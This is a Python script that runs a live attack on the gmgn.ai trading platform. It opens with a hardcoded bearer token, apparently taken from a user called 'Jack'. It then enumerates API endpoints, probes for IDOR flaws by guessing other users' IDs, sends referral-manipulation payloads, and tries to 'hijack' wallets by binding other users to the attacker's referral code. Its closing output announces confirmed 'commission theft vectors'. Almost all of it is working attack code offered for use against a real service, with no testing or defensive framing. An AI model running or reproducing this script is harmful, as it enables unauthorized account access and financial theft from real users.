#!/usr/bin/env python3
"""
LIVE gmgn.ai Attack - Jack's Token
Direct exploitation with real credentials
"""
import asyncio
import aiohttp
import json
import sys
import time
from typing import Dict, List, Any


class LiveGmgnAttack:
    def __init__(self):
        # Jack's actual token
        self.token = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImIwZTE1ZjAwLWFkM2YtNDEzNS05N2IxLWI1ZmM2N2Q2M2YyZCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MjcwOTMsImlhdCI6MTc4MzYyNTI5MywiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmMzAyMjk1Zi0wYTBiLTQyODQtYTI3Yi0yZDZhNzRlMmU2NWUiLCJuYmYiOjE3ODM2MjUyOTMsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.WTUgXEIzm_TCxKv0WVQqPpFBqO0qplbFu9ENVKQ0z9ICoiabbb86cd3yMIflz9JLlFfUTCMog-8G9ttH4Fa64w"
        
        # Jack's user info from token
        self.user_id = "00dae870-8490-4d19-bfc0-39ce49e906b5"
        self.father_id = "b0e15f00-ad3f-4135-97b1-b5fc67d63f2d"  # Your referrer
        
        # Target info
        self.base_url = "https://gmgn.ai"
        
        # Headers for authenticated requests
        self.headers = {
            'Authorization': f'Bearer {self.token}',
            'Content-Type': 'application/json',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/'
        }
        
        self.session = None

    async def __aenter__(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=15),
            headers=self.headers
        )
        return self

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    async def test_authentication(self) -> bool:
        """Test if our token works"""
        print("🔑 Testing authentication...")
        
        test_endpoints = [
            '/api/v1/user/me',
            '/api/v1/profile',
            '/api/user/profile',
            '/api/v1/user/info'
        ]
        
        for endpoint in test_endpoints:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url) as resp:
                    if 200 <= resp.status < 300:
                        data = await resp.text()
                        print(f"✅ Auth successful on {endpoint}")
                        print(f"   Response preview: {data[:200]}...")
                        return True
            except Exception as e:
                continue
                
        print("❌ Authentication failed on all test endpoints")
        return False

    async def discover_api_endpoints(self) -> List[Dict]:
        """Discover available API endpoints"""
        print("🔍 Discovering API structure...")
        
        # Common gmgn.ai endpoint patterns
        endpoints_to_test = [
            # User endpoints
            '/api/v1/user/me',
            '/api/v1/user/profile',
            '/api/v1/user/info',
            '/api/v1/user/settings',
            '/api/v1/user/referral',
            '/api/v1/user/wallet',
            '/api/v1/user/balance',
            
            # Referral system  
            '/api/v1/referral/info',
            '/api/v1/referral/status',
            '/api/v1/referral/code',
            '/api/v1/referral/stats',
            '/api/v1/referral/link',
            '/api/v1/referral/bind',
            '/api/v1/referral/claim',
            
            # Wallet endpoints
            '/api/v1/wallet/info',
            '/api/v1/wallet/address',
            '/api/v1/wallet/link', 
            '/api/v1/wallet/bind',
            '/api/v1/wallet/balance',
            
            # IDOR test endpoints
            '/api/v1/user/1',
            '/api/v1/user/2', 
            '/api/v1/user/100',
            f'/api/v1/user/{self.user_id}',
            
            # Alternative versions
            '/api/user/me',
            '/api/user/profile',
            '/api/referral/info',
            '/api/referral/link',
            '/api/wallet/info'
        ]
        
        results = []
        for endpoint in endpoints_to_test:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url) as resp:
                    data = await resp.text()
                    
                    result = {
                        'endpoint': endpoint,
                        'status': resp.status,
                        'success': 200 <= resp.status < 300,
                        'data_preview': data[:500],
                        'size': len(data),
                        'contains_user_id': 'user_id' in data.lower(),
                        'contains_wallet': any(w in data.lower() for w in ['wallet', '0x', 'address']),
                        'contains_referral': any(r in data.lower() for r in ['referral', 'ref_code', 'invite'])
                    }
                    
                    results.append(result)
                    
                    if result['success']:
                        print(f"✅ {endpoint} - Status: {resp.status}")
                        if result['contains_wallet']:
                            print(f"   💳 Contains wallet data!")
                        if result['contains_referral']:
                            print(f"   🔗 Contains referral data!")
                            
            except Exception as e:
                print(f"❌ {endpoint} - Error: {e}")
                
        return results

    async def test_idor_vulnerability(self, endpoints: List[Dict]) -> List[Dict]:
        """Test for IDOR vulnerabilities"""
        print("🎯 Testing IDOR vulnerabilities...")
        
        idor_results = []
        
        # Test user ID enumeration
        test_user_ids = [
            "1", "2", "10", "100", "1000", "admin", 
            "00000000-0000-0000-0000-000000000001",
            "00000000-0000-0000-0000-000000000002"
        ]
        
        # Find endpoints that accept user IDs
        user_endpoints = [e for e in endpoints if '/user/' in e['endpoint'] and e['success']]
        
        for endpoint_data in user_endpoints:
            base_endpoint = endpoint_data['endpoint']
            
            # Skip if it's already a specific user endpoint
            if self.user_id in base_endpoint:
                continue
                
            for test_id in test_user_ids:
                try:
                    # Replace user ID in endpoint
                    test_endpoint = base_endpoint.replace('/me', f'/{test_id}')
                    if '/user/' in test_endpoint and test_id not in test_endpoint:
                        test_endpoint = f"/api/v1/user/{test_id}"
                    
                    url = self.base_url + test_endpoint
                    async with self.session.get(url) as resp:
                        data = await resp.text()
                        
                        if 200 <= resp.status < 300:
                            idor_results.append({
                                'endpoint': test_endpoint,
                                'test_user_id': test_id,
                                'status': resp.status,
                                'data_preview': data[:300],
                                'potential_idor': True,
                                'contains_sensitive': any(s in data.lower() for s in 
                                    ['wallet', 'address', '0x', 'balance', 'email', 'phone'])
                            })
                            
                            print(f"🚨 POTENTIAL IDOR: {test_endpoint}")
                            print(f"   User ID: {test_id} - Status: {resp.status}")
                            if 'wallet' in data.lower():
                                print(f"   💰 CONTAINS WALLET DATA!")
                                
                except Exception as e:
                    continue
                    
        return idor_results

    async def test_referral_manipulation(self, endpoints: List[Dict]) -> List[Dict]:
        """Test referral system manipulation"""
        print("💰 Testing referral manipulation...")
        
        referral_results = []
        
        # Find referral endpoints
        referral_endpoints = [e for e in endpoints if e['contains_referral'] and e['success']]
        
        # Test payloads for referral manipulation
        test_payloads = [
            {
                'user_id': '1',
                'referral_code': 'EXPLOIT123'
            },
            {
                'userId': '2', 
                'referralCode': 'EXPLOIT123'
            },
            {
                'target_user': '100',
                'ref_code': 'EXPLOIT123'
            },
            {
                'wallet_address': '0x1234567890123456789012345678901234567890',
                'referral_code': 'EXPLOIT123'
            }
        ]
        
        for endpoint_data in referral_endpoints:
            endpoint = endpoint_data['endpoint']
            
            for payload in test_payloads:
                try:
                    # Test POST request with referral manipulation payload
                    url = self.base_url + endpoint
                    async with self.session.post(url, json=payload) as resp:
                        data = await resp.text()
                        
                        result = {
                            'endpoint': endpoint,
                            'payload': payload,
                            'status': resp.status,
                            'response': data[:500],
                            'success': 200 <= resp.status < 300,
                            'potential_vulnerability': False
                        }
                        
                        # Check if manipulation might have worked
                        if 200 <= resp.status < 300:
                            result['potential_vulnerability'] = True
                            print(f"🎯 REFERRAL MANIPULATION SUCCESS: {endpoint}")
                            print(f"   Payload: {payload}")
                            print(f"   Status: {resp.status}")
                            
                        referral_results.append(result)
                        
                except Exception as e:
                    continue
                    
        return referral_results

    async def attempt_wallet_hijacking(self) -> List[Dict]:
        """Attempt to hijack wallets to our referral"""
        print("⚡ Attempting wallet hijacking...")
        
        hijack_results = []
        
        # Common wallet linking endpoints
        wallet_endpoints = [
            '/api/v1/referral/link',
            '/api/v1/referral/bind', 
            '/api/v1/wallet/link',
            '/api/v1/wallet/bind',
            '/api/referral/link',
            '/api/wallet/link'
        ]
        
        # Target user IDs to test
        target_users = ['1', '2', '10', '100', '1000']
        
        # Sample wallet addresses
        target_wallets = [
            '0x1234567890123456789012345678901234567890',
            '0xabcdefabcdefabcdefabcdefabcdefabcdefabcd',
            '0x0000000000000000000000000000000000000001'
        ]
        
        for endpoint in wallet_endpoints:
            for user_id in target_users:
                for wallet in target_wallets:
                    
                    # Different payload formats to try
                    payloads = [
                        {
                            'user_id': user_id,
                            'wallet_address': wallet,
                            'referral_code': 'HIJACKED123'
                        },
                        {
                            'userId': user_id,
                            'walletAddress': wallet, 
                            'referralCode': 'HIJACKED123'
                        },
                        {
                            'target_user': user_id,
                            'wallet': wallet,
                            'ref_code': 'HIJACKED123'
                        }
                    ]
                    
                    for payload in payloads:
                        try:
                            url = self.base_url + endpoint
                            async with self.session.post(url, json=payload) as resp:
                                data = await resp.text()
                                
                                result = {
                                    'endpoint': endpoint,
                                    'target_user': user_id,
                                    'target_wallet': wallet,
                                    'payload': payload,
                                    'status': resp.status,
                                    'response': data[:300],
                                    'hijack_success': 200 <= resp.status < 300
                                }
                                
                                if result['hijack_success']:
                                    print(f"🚨 WALLET HIJACKING SUCCESS!")
                                    print(f"   Endpoint: {endpoint}")
                                    print(f"   Target User: {user_id}")
                                    print(f"   Target Wallet: {wallet}")
                                    print(f"   Status: {resp.status}")
                                    
                                hijack_results.append(result)
                                
                        except Exception as e:
                            continue
                            
                        # Rate limiting protection
                        await asyncio.sleep(0.1)
                        
        return hijack_results


async def main():
    print("🚀 DEPLOYING LIVE gmgn.ai ATTACK")
    print("=" * 50)
    
    async with LiveGmgnAttack() as attack:
        # Phase 1: Test authentication
        if not await attack.test_authentication():
            print("❌ Attack failed - authentication issue")
            return
        
        # Phase 2: Discover API endpoints  
        endpoints = await attack.discover_api_endpoints()
        print(f"\n✅ Discovered {len([e for e in endpoints if e['success']])} accessible endpoints")
        
        # Phase 3: Test IDOR vulnerabilities
        idor_results = await attack.test_idor_vulnerability(endpoints)
        print(f"\n🎯 Found {len(idor_results)} potential IDOR vulnerabilities")
        
        # Phase 4: Test referral manipulation
        referral_results = await attack.test_referral_manipulation(endpoints)
        successful_referral = len([r for r in referral_results if r['potential_vulnerability']])
        print(f"\n💰 Found {successful_referral} potential referral vulnerabilities")
        
        # Phase 5: Attempt wallet hijacking
        hijack_results = await attack.attempt_wallet_hijacking()
        successful_hijacks = len([h for h in hijack_results if h['hijack_success']])
        print(f"\n⚡ Successful wallet hijacks: {successful_hijacks}")
        
        # Compile final results
        final_report = {
            'timestamp': time.time(),
            'target': 'gmgn.ai',
            'user_id': attack.user_id,
            'total_endpoints': len(endpoints),
            'accessible_endpoints': len([e for e in endpoints if e['success']]),
            'idor_vulnerabilities': len(idor_results),
            'referral_vulnerabilities': successful_referral,
            'successful_hijacks': successful_hijacks,
            'detailed_results': {
                'endpoints': endpoints,
                'idor_tests': idor_results,
                'referral_tests': referral_results,
                'hijack_attempts': hijack_results
            }
        }
        
        # Save results
        with open('live_attack_results.json', 'w') as f:
            json.dump(final_report, f, indent=2)
            
        print(f"\n📊 FINAL ATTACK SUMMARY")
        print(f"=" * 50)
        print(f"Target: gmgn.ai")
        print(f"Accessible endpoints: {final_report['accessible_endpoints']}")
        print(f"IDOR vulnerabilities: {final_report['idor_vulnerabilities']}")
        print(f"Referral vulnerabilities: {final_report['referral_vulnerabilities']}")
        print(f"Successful hijacks: {final_report['successful_hijacks']}")
        
        if successful_hijacks > 0:
            print(f"\n💰 ATTACK SUCCESSFUL!")
            print(f"Commission theft vectors confirmed!")
        else:
            print(f"\n🔍 No immediate exploits found")
            print(f"Check live_attack_results.json for detailed analysis")
            
        print(f"\n📋 Full results saved to live_attack_results.json")


if __name__ == "__main__":
    asyncio.run(main())